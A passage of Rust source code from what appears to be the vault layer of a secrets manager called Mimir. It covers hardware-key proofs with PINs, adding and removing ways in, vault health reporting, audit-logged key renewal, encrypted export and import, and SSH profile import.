            KeyStatus::Ready { tries, sends }
        }
        Err(KeyError::NoKey) => KeyStatus::NoKey,
        // The count cannot be read, or it is one that no key has.
        Err(_) => KeyStatus::NotSupported,
    }
}

/// What came of an attempt at the key: what the key brought, or the
/// answer that says why it brought nothing. The words of a key that
/// refused in words of its own are not passed on.
fn key_said<T>(attempt: Attempt<T>) -> Result<T, Response> {
    match attempt {
        Attempt::Done(brought) => Ok(brought),
        Attempt::Held(held) => {
            let (why, tries) = match held {
                Held::TriesUnknown => (KeyHeld::TriesUnknown, None),
                Held::Reserve { left } => (KeyHeld::Reserve, Some(left)),
                Held::RunLimit => (KeyHeld::RunLimit, None),
                Held::NotAPin => (KeyHeld::NotAPin, None),
                Held::Unconfirmed { left } => (KeyHeld::Unconfirmed, Some(left)),
            };
            Err(Response::KeyHeld { why, tries })
        }
        Attempt::Refused { why, left } => {
            let why = match why {
                KeyError::NoKey => KeyRefusal::NoKey,
                KeyError::WrongPin => KeyRefusal::WrongPin,
                KeyError::NeedsReplug => KeyRefusal::NeedsReplug,
                KeyError::Locked => KeyRefusal::Locked,
                KeyError::NotTouched => KeyRefusal::NotTouched,
                KeyError::NotSupported => KeyRefusal::NotSupported,
                // Whoever asked for one way says what this means there
                // ([`way_said`], [`told_apart`]).
                KeyError::NotThisKey | KeyError::Other(_) => KeyRefusal::Other,
            };
            Err(Response::KeyRefused { why, tries: left })
        }
    }
}

/// [`key_said`] for the question of one way: a key that says "this is not
/// mine" is no way in, as one whose answer opens nothing. A refusal under
/// that name that cost a try stays a refusal of the key, with its count.
fn way_said<T>(key: &KeyGuard, attempt: Attempt<T>) -> Result<T, Response> {
    if key.not_this_key(&attempt) {
        return Err(no_way_in());
    }
    key_said(attempt)
}

/// Asks the key that is to become a way in for every hardware key the vault
/// knows, before anything is made on it: the one place that says whether
/// two ways are one device (`docs/SPEC.md`, "Derselbe Hardware-Schlüssel
/// wird nicht zweimal eingetragen"). Every question goes through the guard
/// with the PIN typed for this request. The key answers: it is a way
/// already. It says "not mine", and no try is gone: another device. Anything
/// else ends it with what the key said; Mimir could not tell.
///
/// The first question shows whether the PIN is right: after a wrong one
/// nothing more is sent.
fn told_apart(
    vault: &Vault,
    key: &mut KeyGuard,
    pin: &Secret,
    confirmed: bool,
) -> Result<Apart, Response> {
    vault
        .tell_apart(|question| {
            let said = key.answer(
                pin,
                confirmed,
                &question.relying_party,
                &question.credential,
                &question.salt,
            );
            if key.not_this_key(&said) {
                return Ok(Mine::No);
            }
            // What it answered is wiped here: that it did is what counts.
            key_said(said).map(|_wiped| Mine::Yes)
        })
        .map_err(|why| match why {
            NotApart::Vault(failure) => vault_refusal(failure),
            NotApart::Key(refused) => refused,
        })
}

/// The vault of this run, if there is one and it is set up. Without that
/// there is nothing a proof could be checked against.
fn vault_there(vault: Option<&Vault>) -> Result<&Vault, Response> {
    let vault = vault.ok_or_else(no_vault)?;
    if vault.state() == VaultState::NotSetUp {
        return Err(vault_refusal(SecretError::NotSetUp));
    }
    Ok(vault)
}

/// Checks a proof and nothing else. A master password is checked by the
/// vault, with the work of opening whether it is right or wrong. A
/// hardware key is asked for its answer, through the guard and with the
/// PIN typed for this proof, and the vault checks the answer.
///
/// `key` is the turn at the key of whoever asks, which a proof by key
/// needs.
///
/// `memory` is asked first, and there is no proof without it (finding
/// NT-M5 of the review of 25 December 2026): checking a master password
/// derives the key of the vault from it "as opening does", and a proof by
/// hardware key takes a PIN and the key's answer. In a run whose vault is
/// shut (an unprotected memory without the user's choice, or a start with
/// code loaded into Mimir) none of that is to be in this memory, so every
/// request that takes a proof is refused before anything is derived or a
/// key is touched: deleting the vault, removing a way, adding a key,
/// taking the vault over, making the seals anew, exporting. This is the
/// one place; the requests that open or set up the vault, give it a new
/// master password or keep a hardware key's answer ask the same guard
/// themselves.
fn prove(
    memory: &MemoryGuard,
    vault: &Vault,
    key: Option<&mut KeyGuard>,
    proof: &VaultProof,
) -> Result<(), Response> {
    memory.lets_open()?;
    match proof {
        // What was proved before is for a key that is added and nothing else
        // ([`add_key`]), which does not come here with it.
        VaultProof::Before {} => Err(proof_over()),
        VaultProof::Master { master } => {
            vault.proves_master(&secret(master)).map_err(vault_refusal)
        }
        VaultProof::Key {
            way,
            pin,
            confirmed,
        } => {
            // A way that is not there proves nothing, and no key is
            // touched to find that out.
            let question = match vault.key_question(way) {
                Ok(question) => question,
                Err(SecretError::NoSuchWay) => return Err(no_way_in()),
                Err(failure) => return Err(vault_refusal(failure)),
            };
            let Some(key) = key else {
                return Err(no_key_in_this_run());
            };
            let said = key.answer(
                &secret(pin),
                *confirmed,
                &question.relying_party,
                &question.credential,
                &question.salt,
            );
            let answer = way_said(key, said)?;
            match vault.proves_key(way, &answer) {
                Ok(()) => Ok(()),
                Err(SecretError::Wrong | SecretError::NoSuchWay) => Err(no_way_in()),
                Err(failure) => Err(vault_refusal(failure)),
            }
        }
    }
}

/// The first step of a request whose only business with the key is its
/// proof: the vault, once the proof holds. The turn at the key ends with
/// the proof.
fn proved<'a>(
    memory: &MemoryGuard,
    vault: Option<&'a Vault>,
    key: Option<&Mutex<KeyGuard>>,
    proof: &VaultProof,
) -> Result<&'a Vault, Response> {
    // Before the turn at the key is taken, too.
    memory.lets_open()?;
    let vault = vault_there(vault)?;
    let mut turn = match proof {
        VaultProof::Key { .. } => Some(at_key(key)?),
        VaultProof::Master { .. } | VaultProof::Before {} => None,
    };
    prove(memory, vault, turn.as_deref_mut(), proof)?;
    Ok(vault)
}

/// The same for what needs the vault open: it was open when the proof was
/// made, too. A proof over a locked vault is checked against whatever head
/// lies there (`Vault::head_to_prove`), so it is none for a vault that was
/// opened since (finding H2 of the review of `ea61f7d0`). A wrong proof is
/// said first, as before.
fn proved_open<'a>(
    memory: &MemoryGuard,
    vault: Option<&'a Vault>,
    key: Option<&Mutex<KeyGuard>>,
    proof: &VaultProof,
) -> Result<&'a Vault, Response> {
    proved_open_while(memory, vault, key, proof, || {})
}

/// [`proved_open`]; `meanwhile` is what somebody else does right after the
/// proof.
fn proved_open_while<'a>(
    memory: &MemoryGuard,
    vault: Option<&'a Vault>,
    key: Option<&Mutex<KeyGuard>>,
    proof: &VaultProof,
    meanwhile: impl FnOnce(),
) -> Result<&'a Vault, Response> {
    let opening = vault.and_then(Vault::opening);
    let vault = proved(memory, vault, key, proof)?;
    meanwhile();
    still_open(vault, opening)?;
    Ok(vault)
}

/// Whether the vault is open by the very opening it was open by before the
/// proof (`Vault::opening`). One that was locked in between may have been
/// opened again since, and the proof was held against any head (finding L8 of
/// the review of `9e941716`).
fn still_open(vault: &Vault, opening: Option<u64>) -> Result<(), Response> {
    if opening.is_none() || vault.opening() != opening {
        return Err(vault_refusal(SecretError::Locked));
    }
    vault_open(vault)
}

/// The ways into the vault as they are shown: the master password first,
/// then the hardware keys in the order they were added. A vault that is
/// not set up has its name and no way in.
fn vault_ways(vault: &Vault) -> Response {
    let ways = match vault.ways() {
        Ok(ways) => ways,
        Err(SecretError::NotSetUp) => Vec::new(),
        Err(failure) => return vault_refusal(failure),
    };
    let mut ways: Vec<VaultWay> = ways
        .into_iter()
        .map(|way| VaultWay {
            id: way.id,
            kind: match way.kind {
                WayKind::MasterPassword => VaultWayKind::MasterPassword,
                WayKind::HardwareKey => VaultWayKind::HardwareKey,
            },
            name: way.name,
        })
        .collect();
    // Ways of one kind stay in the order the vault names them in.
    ways.sort_by_key(|way| way.kind != VaultWayKind::MasterPassword);
    Response::VaultWays {
        name: vault.name(),
        ways,
    }
}

/// Opens the vault with the hardware key of one of its ways.
fn unlock_with_key(
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    way: &str,
    pin: &SecretText,
    confirmed: bool,
) -> Result<Response, Response> {
    let vault = vault_there(vault)?;
    // A way that is not there, or is no hardware key, costs no touch.
    let question = vault.key_question(way).map_err(vault_refusal)?;
    let mut turn = at_key(key)?;
    let said = turn.answer(
        &secret(pin),
        confirmed,
        &question.relying_party,
        &question.credential,
        &question.salt,
    );
    let answer = way_said(&turn, said)?;
    drop(turn);
    match vault.unlock_with_key(way, &answer) {
        Ok(()) => Ok(vault_state(
            Some(vault),
            &crate::vault_seen::VaultSeen::new(),
        )),
        // The key answered, and it is not the key of this way.
        Err(SecretError::Wrong) => Err(no_way_in()),
        Err(failure) => Err(vault_refusal(failure)),
    }
}

/// Makes the hardware key that is plugged in a way into the open vault.
///
/// First the key is asked for every hardware key the vault knows, one call
/// and maybe one touch each ([`told_apart`]): the same device is no second
/// way in. After that nothing about the PIN is in doubt, and nothing was
/// made on the key.
///
/// Then three calls go to the key, and the user touches it for each: with the
/// PIN the user typed for this request, each through the guard, the key
/// makes a credential (asked to bind its PIN into it), then it answers a
/// salt nobody has used before; then it is asked the same without any PIN,
/// which tells whether the PIN is really needed. The second call is made
/// only if the first was done. The PIN is then known to be right, so this
/// is not a second try of a PIN in doubt. If the second call is held or
/// refused, no way is added and the answer says what the key said.
///
/// A fourth call, and touch, only for a key that refuses the protection
/// of its PIN without taking a try (`Guard::protection_refused`): its
/// credential is made once more without the protection, and the way is
/// recorded as "not bound".
///
/// The proof is a master password, or that a key was proved before
/// ([`VaultProof::Before`], `crate::key_grant`): one key is at the port at a
/// time, so the proving key makes room for the new one between two
/// requests. The grant is asked for before the key is, and stays for
/// another attempt where this one adds nothing.
fn add_key(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    grant: &KeyGrant,
    asked: &NewKeyAsked<'_>,
    now: std::time::Instant,
) -> Result<Response, Response> {
    // Before the turn at the key is taken.
    memory.lets_open()?;
    let vault = vault_there(vault)?;
    // The key is this request's from here to its end, also where the
    // proof is the master password: whether the key is to be had says
    // nothing about the vault, and is known before a second is spent on
    // the master password.
    let mut turn = at_key(key)?;
    let opening = vault.opening();
    if matches!(asked.proof, VaultProof::Before {}) {
        let taken = grant.take(opening, now).ok_or_else(proof_over)?;
        let added = add_this_key(vault, turn, opening, asked);
        if added.is_err() {
            grant.failed(taken);
        }
        return added;
    }
    let guard: &mut KeyGuard = &mut turn;
    prove(memory, vault, Some(guard), asked.proof)?;
    // As in `proved_open`.
    still_open(vault, opening)?;
    add_this_key(vault, turn, opening, asked)
}

/// The key that is to be added, as the user asked for it.
struct NewKeyAsked<'a> {
    proof: &'a VaultProof,
    name: &'a str,
    pin: &'a SecretText,
    confirmed: bool,
}

/// [`add_key`] once a way in was proved: with the key that is plugged in
/// now, whose turn this is. `opening`: the one the proof was made in.
fn add_this_key(
    vault: &Vault,
    mut turn: MutexGuard<'_, KeyGuard>,
    opening: Option<u64>,
    asked: &NewKeyAsked<'_>,
) -> Result<Response, Response> {
    let NewKeyAsked {
        name,
        pin,
        confirmed,
        ..
    } = *asked;
    // Judged before the key is asked for anything: nobody touches a key
    // twice to hear that the vault is locked, has no room, or that the
    // name is none.
    vault.room_for_key(name).map_err(vault_refusal)?;
    // The PIN is in memory for the length of this request and wiped with
    // it.
    let pin = secret(pin);
    // Before anything is made on it: is it a way in already?
    let apart = told_apart(vault, &mut turn, &pin, confirmed)?;
    // The key is told the name of the vault it becomes a way into; what
    // the user calls the key stays in the vault.
    // The key is asked to bind its PIN into the credential, and says what
    // it granted; that is kept with the way, and the page warns of a way
    // whose PIN is not bound (audit of the vault, 25 December 2026, V-M2).
    let made = turn.make_protected_credential(&pin, confirmed, RELYING_PARTY, &vault.name());
    let made = if turn.protection_refused(&made) {
        // The key cannot make this credential with the protection of its
        // PIN (some list it and refuse it for a credential they do not
        // keep). It becomes a way in without it, through the guard once
        // more with every safeguard, and is recorded as "not bound": the
        // page names it with the warning. If the key cannot do this either,
        // the answer says what it said.
        let plain = turn.make_credential(&pin, confirmed, RELYING_PARTY, &vault.name());
        crate::hardware_key::Made {
            credential: key_said(plain)?,
            pin: crate::hardware_key::PinBound::No,
        }
    } else {
        key_said(made)?
    };
    let question = KeyQuestion::for_new_key(made.credential).map_err(vault_refusal)?;
    let answer = key_said(turn.answer(
        &pin,
        confirmed,
        &question.relying_party,
        &question.credential,
        &question.salt,
    ))?;
    // Asked once more, without the PIN: whether the key gives the same
    // answer then is what decides, not what the key says of itself. No PIN
    // goes, so no try can be lost; if nobody touches the key, what the key
    // claimed is recorded as a claim (review of 25 December 2026, VH-M1).
    let without = turn.answer_without_pin(
        &question.relying_party,
        &question.credential,
        &question.salt,
    );
    let pin_bound = crate::hardware_key::pin_proved(made.pin, &answer, &without);
    drop(without);
    drop(turn);
    // The key took its time: a vault that was locked meanwhile gets nothing
    // on a proof from before, also if it is open again.
    still_open(vault, opening)?;
    vault
        .add_protected_hardware_key(
            name,
            &question.credential,
            question.salt,
            &answer,
            pin_bound,
            &apart,
        )
        .map_err(vault_refusal)?;
    Ok(vault_ways(vault))
}

/// Whether a proof is the answer of a hardware key.
fn is_key_proof(proof: &VaultProof) -> bool {
    matches!(proof, VaultProof::Key { .. })
}

/// Removes a way into the open vault, unless too few would be left.
fn remove_way(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    proof: &VaultProof,
    way: &str,
) -> Result<Response, Response> {
    let vault = proved_open(memory, vault, key, proof)?;
    // In format 3 the vault gets a new key: the master password of the
    // proof wraps it for its way, the answers kept for it for the keys.
    let answers = vault.take_answers();
    let master = proof_master(proof);
    let proofs = Proofs {
        master: master.as_ref(),
        keys: &answers,
    };
    let removed = vault.remove_way(way, &proofs);
    if removed.is_err() {
        vault.give_back_answers(answers);
    }
    removed.map_err(vault_refusal)?;
    Ok(vault_ways(vault))
}

/// The master password of a proof, if the proof is one.
fn proof_master(proof: &VaultProof) -> Option<Secret> {
    match proof {
        VaultProof::Master { master } => Some(secret(master)),
        VaultProof::Key { .. } | VaultProof::Before {} => None,
    }
}

/// How the vault stands as a whole: its format, what its index and its
/// files say together (only while it is open: the index opens with its
/// key alone), and which hardware keys have answered for a new key.
fn vault_health(vault: Option<&Vault>) -> Response {
    let names = |ids: Vec<crate::secrets::SecretId>| {
        ids.iter()
            .map(|id| id.as_str().to_owned())
            .collect::<Vec<_>>()
    };
    let mut health = VaultHealth {
        layout: VaultLayout::Unavailable,
        missing: Vec::new(),
        rolled_back: Vec::new(),
        foreign: Vec::new(),
        deleted_while_locked: Vec::new(),
        keys_to_ask: Vec::new(),
        keys_answered: Vec::new(),
        keys_without_pin: Vec::new(),
        keys_pin_changed: Vec::new(),
        keys_pin_claimed: Vec::new(),
        keys_apart: Vec::new(),
        record_orphaned: false,
        ways_changed: false,
        ways_interrupted: false,
        ways_unvouched: false,
        ways_differing: Vec::new(),
        record_set_aside: 0,
        new_key_gives_up: Vec::new(),
    };
    let Some(vault) = vault else {
        return Response::VaultHealth {
            health: Box::new(health),
        };
    };
    health.layout = match vault.layout() {
        Ok(Layout::NotSetUp) => VaultLayout::NotSetUp,
        Ok(Layout::Old) => VaultLayout::Old,
        Ok(Layout::Current) => VaultLayout::Current,
        Err(_) => VaultLayout::Unavailable,
    };
    if vault.state() == VaultState::Unlocked {
        if let Ok(found) = vault.findings() {
            health.missing = names(found.missing);
            health.rolled_back = names(found.rolled_back);
            health.foreign = names(found.foreign);
            health.deleted_while_locked = names(found.deleted_while_locked);
        }
        // What a new key of the vault would make final now: said in the
        // forms before they are sent (third review, VH3-M4).
        for kind in vault.own_given_up().unwrap_or_default() {
            use crate::secrets::GivenUp;
            use mimir_proto::VaultGivenUp as Told;
            let told = match kind {
                GivenUp::Seals => Told::Seals,
                GivenUp::RecordKey | GivenUp::EarlierRecordKey => Told::EarlierRecord,
                GivenUp::IsolationMarks => Told::IsolationMarks,
                GivenUp::WayRecord => Told::WayRecord,
                GivenUp::Restrictions => Told::Restrictions,
                GivenUp::LogEnds => Told::LogEnds,
            };
            if !health.new_key_gives_up.contains(&told) {
                health.new_key_gives_up.push(told);
            }
        }
    }
    let answered = vault.answered();
    if let Ok(ways) = vault.ways() {
        health.keys_to_ask = ways
            .into_iter()
            .filter(|way| way.kind == WayKind::HardwareKey && !answered.contains(&way.id))
            .map(|way| VaultWay {
                id: way.id,
                kind: VaultWayKind::HardwareKey,
                name: way.name,
            })
            .collect();
    }
    health.keys_answered = answered;
    // Known without the key of the vault, so also while it is locked: the
    // hardware keys whose PIN is not known to be part of what they answer
    // with (audit of the vault, 25 December 2026, V-M2).
    // The word in the head is a hint anybody who can write the file can
    // change. What each key granted is kept under the key of the vault, and
    // read while it is open: a key is named if either says "not bound", and
    // a way whose head says something else than the vault keeps is named as
    // changed (review of 25 December 2026, VH-M2).
    // Whether the ways in the head are the ones the vault keeps under its
    // key; known only while it is open.
    // Three answers, never one word for all (second review, VH2-M5): a
    // change that broke off is not "changed from outside", and a record
    // that is gone is neither.
    let stand = vault.ways_stand().ok();
    health.ways_changed = stand == Some(crate::secrets::WaysStand::Changed);
    health.ways_interrupted = stand == Some(crate::secrets::WaysStand::Interrupted);
    health.ways_unvouched = stand == Some(crate::secrets::WaysStand::Lost);
    let differing = vault.ways_differing().unwrap_or_default();
    // Which keys are known to be different devices; none while it is
    // locked, and none where that cannot be read.
    health.keys_apart = vault.keys_apart().unwrap_or_default();
    let kept = vault.kept_pins().ok();
    for way in vault.ways().unwrap_or_default() {
        if differing.contains(&way.id) {
            health.ways_differing.push(VaultWay {
                id: way.id.clone(),
                kind: match way.kind {
                    WayKind::HardwareKey => VaultWayKind::HardwareKey,
                    WayKind::MasterPassword => VaultWayKind::MasterPassword,
                },
                name: way.name.clone(),
            });
        }
        if way.kind != WayKind::HardwareKey {
            continue;
        }
        let unknown = crate::hardware_key::PinBound::Unknown;
        let hint = way.pin.unwrap_or(unknown);
        let sealed = kept
            .as_ref()
            .map(|kept| kept.get(&way.id).copied().unwrap_or(unknown));
        let told = VaultWay {
            id: way.id,
            kind: VaultWayKind::HardwareKey,
            name: way.name,
        };
        if sealed.is_some_and(|sealed| sealed != hint) {
            health.keys_pin_changed.push(told.clone());
        }
        if !hint.holds() || sealed.is_some_and(|sealed| !sealed.holds()) {
            health.keys_without_pin.push(told);
        } else if sealed.unwrap_or(hint).is_claim() {
            // Bound as far as the key says; nobody tried it without the PIN.
            health.keys_pin_claimed.push(told);
        }
    }
    Response::VaultHealth {
        health: Box::new(health),
    }
}

/// Asks the hardware key of a way for its answer to a new salt, for a new
/// key of the vault, and keeps the answer in the vault until then. Through
/// the guard, with the PIN typed for this request, as every PIN.
fn answer_for_new_key(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    way: &str,
    pin: &SecretText,
    confirmed: bool,
) -> Result<Response, Response> {
    // A PIN and the answer of a key, kept in this memory: not in a run
    // whose vault is shut (see [`prove`]).
    memory.lets_open()?;
    let vault = vault_there(vault)?;
    // A way that is not there, or no hardware key, costs no touch.
    let question = vault
        .questions_for_new_key(None)
        .map_err(vault_refusal)?
        .into_iter()
        .find(|(known, _)| known.id == way)
        .map(|(_, question)| question)
        .ok_or_else(no_way_in)?;
    let mut turn = at_key(key)?;
    let said = turn.answer(
        &secret(pin),
        confirmed,
        &question.relying_party,
        &question.credential,
        &question.salt,
    );
    let answer = way_said(&turn, said)?;
    drop(turn);
    vault.keep_answer(KeyAnswer {
        way: way.to_owned(),
        salt: question.salt,
        answer,
    });
    Ok(vault_health(Some(vault)))
}

/// Takes the vault of format 2 over into format 3, on the user's word and
/// with a proof (`docs/SPEC.md`, "Übernahme eines Tresors im Format 2").
fn take_over_vault(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    proof: &VaultProof,
) -> Result<Response, Response> {
    let vault = proved_open(memory, vault, key, proof)?;
    let answers = vault.take_answers();
    let master = proof_master(proof);
    let proofs = Proofs {
        master: master.as_ref(),
        keys: &answers,
    };
    let taken = vault.take_over(&proofs);
    if taken.is_err() {
        vault.give_back_answers(answers);
    }
    taken.map_err(vault_refusal)?;
    Ok(vault_health(Some(vault)))
}

/// Makes the key and the index of the seals over rights entries anew,
/// while they do not read (`docs/SPEC.md`, "Siegel neu anlegen"): only
/// with the vault open and a fresh proof of it, as every heavy step on the
/// page "Vault", and only after the entry of the core's own log
/// (`seals_started_anew`, nothing beside it). An open vault alone is not
/// enough: a process that finds it open must not take the alarm away.
/// Nothing is sealed by it ([`crate::seal::Seals::start_anew`]); every
/// rights entry then waits on the page "AI" for the user to confirm it.
fn start_seals_anew(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    seals: &crate::seal::Seals,
    log: Option<&AuditLog>,
    proof: &VaultProof,
) -> Result<Response, Response> {
    proved_open(memory, vault, key, proof)?;
    // Said before the log is written: seals that read are not made anew.
    if seals.state() != crate::seal::SealState::Unreadable {
        return Err(error(
            ErrorCode::Invalid,
            "the seals read: there is nothing to make anew",
        ));
    }
    let changed = UsersChange::SealsStartedAnew;
    after_its_entry(log, changed, SEALS_NOT_LOGGED, || {
        if seals.start_anew() {
            Ok(Response::Done)
        } else {
            Err(error(
                ErrorCode::Unavailable,
                "the vault did not take the new key or index of the seals",
            ))
        }
    })
}

/// Makes the key of an orphaned record anew (`RecordStore::make_key_anew`;
/// `docs/SPEC.md`, "Schlüssel der Aufzeichnung neu anlegen"): the user's
/// act of its own, with the vault open and a fresh proof, and only after
/// its entry in the core's own log (`vault_record_key_anew`). It does this
/// and nothing else: the seals have their own request, so that what the
/// user agreed to on a form is what happens (second review of 25 December
/// 2026, VH2-M4). Refused while the record is not orphaned.
fn make_record_key_anew(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    record: Option<&RecordStore>,
    log: Option<&AuditLog>,
    proof: &VaultProof,
) -> Result<Response, Response> {
    proved_open(memory, vault, key, proof)?;
    // Offered as well while its last step is still to do (the key is
    // made, old files of isolation are not set aside yet).
    let waits = |record: &&RecordStore| record.key_is_orphaned() || record.anew_unfinished();
    let Some(record) = record.filter(waits) else {
        return Err(error(
            ErrorCode::Invalid,
            "the record has its key: there is nothing to make anew",
        ));
    };
    // In the log first, or it does not happen.
    let changed = UsersChange::VaultRecordKeyAnew;
    after_its_entry(log, changed, KEY_NOT_LOGGED, || {
        record
            .make_key_anew(crate::hook_server::now_ms())
            .map_err(|(step, _)| key_anew_refusal(step))
    })?;
    Ok(Response::Done)
}

/// What the user is told when a step of making the key of the record anew
/// did not get done: true at each step (third review of 25 December 2026,
/// VH3-M2; before, every failure said that the vault did not take the key,
/// also after it had).
fn key_anew_refusal(step: record::AnewStep) -> Response {
    match step {
        record::AnewStep::NotNeeded => error(
            ErrorCode::Invalid,
            "the record has its key: there is nothing to make anew",
        ),
        record::AnewStep::Closing => error(
            ErrorCode::Unavailable,
            "the vault did not take the marks of isolation (they may be missing or damaged): \
             nothing was changed, no key was made; a new master password resets the marks",
        ),
        record::AnewStep::Key => error(
            ErrorCode::Unavailable,
            "the vault did not take the new key of the record: nothing else was changed",
        ),
        record::AnewStep::Aside => error(
            ErrorCode::Unavailable,
            "the key of the record is made anew; setting the old files of isolation aside \
             did not finish: do it again, or open the vault again",
        ),
    }
}

/// Makes a change of the user's whose entry in the core's own log comes
/// first: without it nothing is done, and `not_logged` says so. If the change
/// fails, a second entry says that ([`crate::audit::change`]).
fn after_its_entry<T>(
    log: Option<&AuditLog>,
    changed: UsersChange,
    not_logged: &str,
    make: impl FnOnce() -> Result<T, Response>,
) -> Result<T, Response> {
    let refused = || error(ErrorCode::Unavailable, not_logged);
    let log = log.ok_or_else(refused)?;
    Intent::new(changed)
        .carry_out(log, make)
        .map_err(|_| refused())?
}

/// What the user hears where that entry could not be written.
const SEALS_NOT_LOGGED: &str = "the log cannot be written: the seals were not made anew";
const KEY_NOT_LOGGED: &str = "the log cannot be written: the key of the record was not made anew";
const VAULT_NOT_LOGGED: &str = "the log cannot be written: nothing was done with the vault";

/// Deletes the vault with everything in it: only with a proof, and only
/// if the user typed its name out. The vault does not have to be open.
fn delete_vault(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    seals: &crate::seal::Seals,
    proof: &VaultProof,
    name: &str,
) -> Result<Response, Response> {
    let vault = proved(memory, vault, key, proof)?;
    // Only now the name: a vault whose directory has no name cannot be
    // named, and is not deleted from here.
    let own = vault.name();
    if own.is_empty() || name != own {
        return Err(error(
            ErrorCode::Invalid,
            "this is not the name of the vault",
        ));
    }
    // What the vault did not write stays in its directory, and the answer
    // has no word for that: it says what the vault is now and what is
    // still kept, as it is found on disk.
    // What the user restricted was put aside before the proof. If another
    // window said a word since, that would be lost with the vault.
    let mut overtaken = false;
    let holds = || {
        overtaken = !seals.limits_end_holds();
        !overtaken
    };
    let destroyed = vault.destroy_while(holds);
    if overtaken {
        return Err(error(
            ErrorCode::Unavailable,
            "a restriction was changed meanwhile, so the vault was not deleted: do it again",
        ));
    }
    destroyed.map_err(vault_refusal)?;
    // Deleted by the user: the latch is lowered right after this, so the
    // vault is "not set up" now, never "missing".
    Ok(vault_state(
        Some(vault),
        &crate::vault_seen::VaultSeen::new(),
    ))
}

// Export and import of the vault (`docs/SPEC.md`, "Export und Import").
// Only into a file sealed under a passphrase of its own; nothing in clear.
// Each is written into the core's own log before it happens, without a path
// and without a name; without that entry nothing happens.

/// The vault, if it is open. A locked vault is said as such.
fn vault_open(vault: &Vault) -> Result<(), Response> {
    if vault.state() == VaultState::Unlocked {
        Ok(())
    } else {
        Err(vault_refusal(SecretError::Locked))
    }
}

/// Exports the open vault into a new file: only with a proof, and only
/// where `Vault::may_export_to` allows it.
fn export_vault(
    memory: &MemoryGuard,
    vault: Option<&Vault>,
    key: Option<&Mutex<KeyGuard>>,
    log: Option<&AuditLog>,
    proof: &VaultProof,
    file: &str,
    passphrase: &SecretText,
) -> Result<Response, Response> {
    let vault = proved_open(memory, vault, key, proof)?;
    let (file, passphrase) = (std::path::Path::new(file), secret(passphrase));
    // What would refuse is said before anything is written, the log too.
    vault
        .may_export_to(file, &passphrase)
        .map_err(vault_refusal)?;
    let changed = UsersChange::VaultExported;
    let written = after_its_entry(log, changed, VAULT_NOT_LOGGED, || {
        vault.export_to(file, &passphrase).map_err(vault_refusal)
    })?;
    Ok(Response::VaultExported {
        secrets: u32::try_from(written).unwrap_or(u32::MAX),
    })
}

/// An export file opened with its passphrase, or why not in words that
/// tell the user what to check.
fn opened_export(file: &str, passphrase: &SecretText) -> Result<Exported, Response> {
    let file = std::path::Path::new(file);
    if !file.is_absolute() {
        return Err(vault_refusal(SecretError::NoPlace));
    }
    read_export(file, &secret(passphrase)).map_err(|failure| match failure {
        SecretError::Wrong => error(
            ErrorCode::WrongSecret,
            "this is not the passphrase of the export, or the file was changed",
        ),
        SecretError::Damaged => error(
            ErrorCode::Invalid,
            "this file is no export of a vault, or it is damaged",
        ),
        other => vault_refusal(other),
    })
}

/// Says what an export file holds against the open vault. Changes
/// nothing.
fn read_vault_export(
    vault: Option<&Vault>,
    file: &str,
    passphrase: &SecretText,
) -> Result<Response, Response> {
    let vault = vault_there(vault)?;
    vault_open(vault)?;
    let exported = opened_export(file, passphrase)?;
    let plan = vault.plan_import(&exported).map_err(vault_refusal)?;
    let names = |ids: Vec<SecretId>| -> Vec<String> {
        ids.into_iter().map(|id| id.as_str().to_owned()).collect()
    };
    Ok(Response::VaultExportHolds {
        new: names(plan.new),
        same: names(plan.same),
        conflicts: names(plan.conflicts),
    })
}

/// Imports an export file into the open vault. The file is read anew: it
/// may have changed since it was looked at. Only the conflicts named in
/// `replace` are replaced.
fn import_vault(
    vault: Option<&Vault>,
    log: Option<&AuditLog>,
    file: &str,
    passphrase: &SecretText,
    replace: &[String],
) -> Result<Response, Response> {
    let vault = vault_there(vault)?;
    vault_open(vault)?;
    let exported = opened_export(file, passphrase)?;
    // A name that is none replaces nothing.
    let replace: Vec<SecretId> = replace
        .iter()
        .filter_map(|name| SecretId::new(name))
        .collect();
    let changed = UsersChange::VaultImported;
    let done = after_its_entry(log, changed, VAULT_NOT_LOGGED, || {
        vault.import(&exported, &replace).map_err(vault_refusal)
    })?;
    let count = |number: usize| u32::try_from(number).unwrap_or(u32::MAX);
    Ok(Response::VaultImported {
        added: count(done.added),
        replaced: count(done.replaced),
        kept: count(done.kept),
        same: count(done.same),
    })
}

/// Takes over the SSH profiles of the Go version from its file. A profile
/// that is here already (the same name for the same user on the same host
/// and port) is left as it is. The file is read and nothing else.
fn import_go_profiles(profiles: &Profiles, file: Option<&std::path::Path>) -> Response {
    let Some(file) = file else {
        return error(
            ErrorCode::Unavailable,
            "the core was not told where the earlier Mimir kept its profiles",
        );
    };
    // Not more than the import takes, whatever the file is.
    let limit = crate::ssh_profile::MAX_IMPORT_BYTES as u64 + 1;
    let mut text = String::new();
    let read = std::fs::File::open(file).and_then(|opened| {
        std::io::Read::read_to_string(&mut std::io::Read::take(opened, limit), &mut text)
    });
    if read.is_err() {
        // Why is not passed on: the reason of the system names the path,
        // and the answer says the one thing the user can check.
        return error(
            ErrorCode::Unavailable,
            "no file with profiles of the earlier Mimir could be read",
        );
    }
    let imported = match crate::ssh_profile::import_go(&text) {
        Ok(imported) => imported,
        Err(refused) => return error(ErrorCode::Invalid, refused.to_string()),
    };
    // Without a kind: the Go version knew none (`docs/SPEC.md`, "Wofür ein
    // Profil ist").
    take_over_profiles(
        profiles,
        imported
            .profiles
            .into_iter()
            .map(|found| (found.profile, None)),
        imported.skipped.len(),
        Profiles::save_imported,
    )
}

/// Copies the SSH profiles of the user's own Mimir into this instance
/// (`docs/SPEC.md`, "Instanzen"). The entries there are read and nothing is
/// written. A copy has an id of its own and nothing that leads to a secret
/// or a key of the other instance; it waits for the user's confirmation.
